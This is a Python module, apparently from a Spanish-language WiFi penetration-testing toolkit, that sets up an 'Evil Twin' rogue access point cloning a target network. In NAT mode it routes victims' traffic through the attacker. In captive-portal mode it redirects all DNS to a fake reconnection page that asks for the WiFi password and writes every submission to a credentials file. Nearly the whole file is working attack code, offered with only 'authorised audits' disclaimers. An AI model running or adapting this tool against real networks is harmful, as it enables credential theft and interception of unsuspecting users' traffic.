#!/usr/bin/env python3
"""Evil Twin / Rogue AP con hostapd + dnsmasq.

Levanta un punto de acceso gemelo (abierto) del objetivo. Dos modos:
  - NAT: da internet real a las victimas a traves de otra interfaz (analisis
    de trafico).
  - Portal cautivo: sirve una pagina que solicita la clave WiFi y la registra
    (opcionalmente la verifica contra un handshake capturado).

Requiere DOS interfaces WiFi (una en modo AP, la del monitor para deauth) o una
compatible con AP. Uso exclusivo en auditorias autorizadas.
"""

import os
import time
import signal
import subprocess

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools,
)
from config.logEvent import logEvent

AP_IP = "10.0.0.1"
AP_CIDR = "10.0.0.1/24"
DHCP_RANGE = "10.0.0.10,10.0.0.250,255.255.255.0,12h"


def _wifiIfaces():
    """Lista las interfaces wifi conocidas por 'iw dev'."""
    res = subprocess.run(["iw", "dev"], capture_output=True, text=True)
    return [ln.split()[1] for ln in res.stdout.splitlines()
            if ln.strip().startswith("Interface")]


def _pickApIface():
    ifaces = _wifiIfaces()
    if not ifaces:
        print(f"{RED}[!] No se detectaron interfaces wifi.{RESET}")
        return None
    print(f"\n{GRAY}Interfaces disponibles para el AP falso:{RESET}")
    for i, name in enumerate(ifaces):
        print(f"  {i}. {name}")
    sel = input("Interfaz para el AP: ").strip()
    if not sel.isdigit() or int(sel) >= len(ifaces):
        print(f"{RED}[!] Seleccion invalida.{RESET}")
        return None
    return ifaces[int(sel)]


def _writeConfigs(workDir, apIface, essid, channel, captive):
    hostapdConf = workDir / "hostapd.conf"
    hostapdConf.write_text(
        f"interface={apIface}\n"
        "driver=nl80211\n"
        f"ssid={essid}\n"
        "hw_mode=g\n"
        f"channel={channel}\n"
        "macaddr_acl=0\n"
        "ignore_broadcast_ssid=0\n"
    )

    dnsmasqConf = workDir / "dnsmasq.conf"
    lines = [
        f"interface={apIface}",
        f"dhcp-range={DHCP_RANGE}",
        f"dhcp-option=3,{AP_IP}",
        f"dhcp-option=6,{AP_IP}",
    ]
    if captive:
        # Resuelve cualquier dominio hacia el portal.
        lines.append(f"address=/#/{AP_IP}")
    else:
        lines.append("server=8.8.8.8")
    dnsmasqConf.write_text("\n".join(lines) + "\n")

    return hostapdConf, dnsmasqConf


def _setupNetwork(apIface, inetIface, captive):
    subprocess.run(["ip", "link", "set", apIface, "down"], capture_output=True)
    subprocess.run(["iw", "dev", apIface, "set", "type", "managed"], capture_output=True)
    subprocess.run(["ip", "link", "set", apIface, "up"], capture_output=True)
    subprocess.run(["ip", "addr", "flush", "dev", apIface], capture_output=True)
    subprocess.run(["ip", "addr", "add", AP_CIDR, "dev", apIface], capture_output=True)
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], capture_output=True)

    if not captive and inetIface:
        subprocess.run(
            ["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", inetIface, "-j", "MASQUERADE"],
            capture_output=True)
        subprocess.run(
            ["iptables", "-A", "FORWARD", "-i", apIface, "-o", inetIface, "-j", "ACCEPT"],
            capture_output=True)
        subprocess.run(
            ["iptables", "-A", "FORWARD", "-i", inetIface, "-o", apIface,
             "-m", "state", "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"],
            capture_output=True)


def _teardown(apIface):
    subprocess.run(["iptables", "--flush"], capture_output=True)
    subprocess.run(["iptables", "-t", "nat", "--flush"], capture_output=True)
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=0"], capture_output=True)
    subprocess.run(["ip", "addr", "flush", "dev", apIface], capture_output=True)


def evilTwin(target):
    """Orquesta el AP gemelo. Requiere hostapd y dnsmasq."""
    if not requireTools("hostapd", "dnsmasq"):
        return
    if not target:
        print(f"{RED}[!] Selecciona primero una red objetivo (Opción 4).{RESET}")
        return

    print(f"\n{YELLOW}[!] Evil Twin: solo en auditorias autorizadas.{RESET}")
    apIface = _pickApIface()
    if not apIface:
        return

    monIface = loadMonitorIface()
    if apIface == monIface:
        print(f"{YELLOW}[!] Usaras la misma interfaz del monitor; no podras deauth en paralelo.{RESET}")

    essid = input(f"ESSID del AP falso [{target['essid']}]: ").strip() or target["essid"]
    channel = input(f"Canal [{target['ch']}]: ").strip() or target["ch"]

    print("\nModo:")
    print("1. Portal cautivo (solicita la clave WiFi)")
    print("2. NAT con salida a internet (otra interfaz)")
    mode = input("Elige el modo [1]: ").strip() or "1"
    captive = mode != "2"

    inetIface = None
    if not captive:
        inetIface = input("Interfaz con internet (p.ej. eth0): ").strip()
        if not inetIface:
            print(f"{RED}[!] Se necesita una interfaz de internet para el modo NAT.{RESET}")
            return

    workDir = capturesPath() / "eviltwin"
    workDir.mkdir(parents=True, exist_ok=True)
    hostapdConf, dnsmasqConf = _writeConfigs(workDir, apIface, essid, channel, captive)

    print(f"{GRAY}[*] Configurando red en {apIface} ({AP_IP})...{RESET}")
    _setupNetwork(apIface, inetIface, captive)

    # DHCP/DNS
    subprocess.run(["pkill", "-f", "dnsmasq"], capture_output=True)
    launchInTerminal("Evil Twin: dnsmasq",
                     f"dnsmasq -C '{dnsmasqConf}' -d", keepOpen=True)
    time.sleep(1)

    portalProc = None
    if captive:
        credsFile = workDir / "credenciales.txt"
        portalScript = _writePortal(workDir, essid, credsFile)
        portalProc = launchInTerminal(
            "Evil Twin: portal cautivo",
            f"python3 '{portalScript}'", keepOpen=True)
        print(f"{GREEN}[+] Portal activo. Credenciales -> {credsFile}{RESET}")

    # AP
    print(f"{GREEN}[+] Levantando AP '{essid}' en canal {channel}...{RESET}")
    launchInTerminal("Evil Twin: hostapd",
                     f"hostapd '{hostapdConf}'", keepOpen=True)
    logEvent(f"Evil Twin levantado: ssid={essid} iface={apIface} captive={captive}")

    print(f"\n{GRAY}[*] AP en marcha. Deten y limpia cuando termines.{RESET}")
    input("Pulsa ENTER para DETENER el Evil Twin y restaurar la red...")

    subprocess.run(["pkill", "hostapd"], capture_output=True)
    subprocess.run(["pkill", "-f", "dnsmasq"], capture_output=True)
    if portalProc:
        try:
            os.killpg(os.getpgid(portalProc.pid), signal.SIGTERM)
        except Exception:
            portalProc.terminate()
    _teardown(apIface)
    print(f"{GREEN}[+] Evil Twin detenido y red restaurada.{RESET}")
    input("\nENTER para volver al menu...")


def _writePortal(workDir, essid, credsFile):
    """Escribe un servidor de portal cautivo minimo y devuelve su ruta."""
    script = workDir / "portal_server.py"
    content = (
        PORTAL_TEMPLATE
        .replace("__ESSID__", essid.replace('"', "").replace("'", ""))
        .replace("__CREDS__", str(credsFile).replace("\\", "/"))
    )
    script.write_text(content)
    return script


# Portal cautivo generico (sin marca real). Sirve una pagina que pide la clave
# y registra lo enviado. Uso solo en pruebas autorizadas. Los marcadores
# __ESSID__ y __CREDS__ se sustituyen al escribir el archivo.
PORTAL_TEMPLATE = r'''#!/usr/bin/env python3
import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs

ESSID = "__ESSID__"
CREDS = "__CREDS__"

PAGE = """<!doctype html><html lang=es><head><meta charset=utf-8>
<meta name=viewport content='width=device-width,initial-scale=1'>
<title>Reconexion de red</title>
<style>
body{font-family:sans-serif;background:#f2f2f2;margin:0;padding:2em}
.card{max-width:380px;margin:2em auto;background:#fff;padding:1.5em;border-radius:8px;box-shadow:0 2px 8px rgba(0,0,0,.1)}
h2{margin-top:0}
input{width:100%;padding:.7em;margin:.5em 0;box-sizing:border-box;border:1px solid #ccc;border-radius:4px}
button{width:100%;padding:.8em;background:#1976d2;color:#fff;border:0;border-radius:4px;font-size:1em}
p{color:#666;font-size:.9em}
</style></head><body>
<div class=card><h2>Red: __ESSID__</h2>
<p>Para continuar, vuelve a introducir la contrasena de la red WiFi.</p>
<form method=POST action=/login>
<input type=password name=password placeholder="Contrasena WiFi" required>
<button type=submit>Conectar</button></form></div></body></html>"""

class H(BaseHTTPRequestHandler):
    def _send(self, body):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(body.encode())
    def do_GET(self):
        self._send(PAGE)
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode(errors="ignore"))
        pwd = data.get("password", [""])[0]
        with open(CREDS, "a", encoding="utf-8") as f:
            f.write("%s | %s | %s\n" % (datetime.datetime.now().isoformat(), ESSID, pwd))
        print("[+] Credencial recibida:", pwd)
        self._send("<p>Conectando... puede tardar unos segundos.</p>")
    def log_message(self, *a):
        pass

if __name__ == "__main__":
    print("[*] Portal cautivo en http://10.0.0.1:80  (ESSID:", ESSID, ")")
    HTTPServer(("0.0.0.0", 80), H).serve_forever()
'''
